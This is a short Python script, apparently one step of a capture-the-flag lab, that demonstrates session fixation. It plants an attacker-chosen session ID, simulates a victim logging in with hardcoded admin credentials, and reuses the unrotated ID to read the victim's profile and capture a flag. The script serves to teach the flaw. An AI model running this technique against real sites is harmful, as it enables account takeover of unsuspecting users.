"""28 Session fixation: plant a session ID on the victim, wait for them to log in, reuse it.
The victim is simulated with a separate requests.Session (a real CTF would use a bot or a link)."""
import requests
from common import BASE, step, show, find_flag, done

step("Does the server accept a session ID we choose?")
attacker = requests.Session()
r = attacker.get(f"{BASE}/fix/start", params={"sid": "attacker-chosen-123"})
show("response", r.json())
show("Set-Cookie", r.headers.get("Set-Cookie"))

step("Victim opens our link (sid fixed), then logs in normally")
victim = requests.Session()
victim.get(f"{BASE}/fix/start", params={"sid": "attacker-chosen-123"})
show("victim login", victim.post(f"{BASE}/fix/login",
                                 data={"user": "admin", "password": "admin-Pa55!"}).json())
show("victim cookie after login", victim.cookies.get("SID"))

step("Session ID was not rotated on login. Attacker uses the same SID")
r = requests.get(f"{BASE}/fix/profile", cookies={"SID": "attacker-chosen-123"})
show("attacker view", r.json())
done(find_flag(r.text))
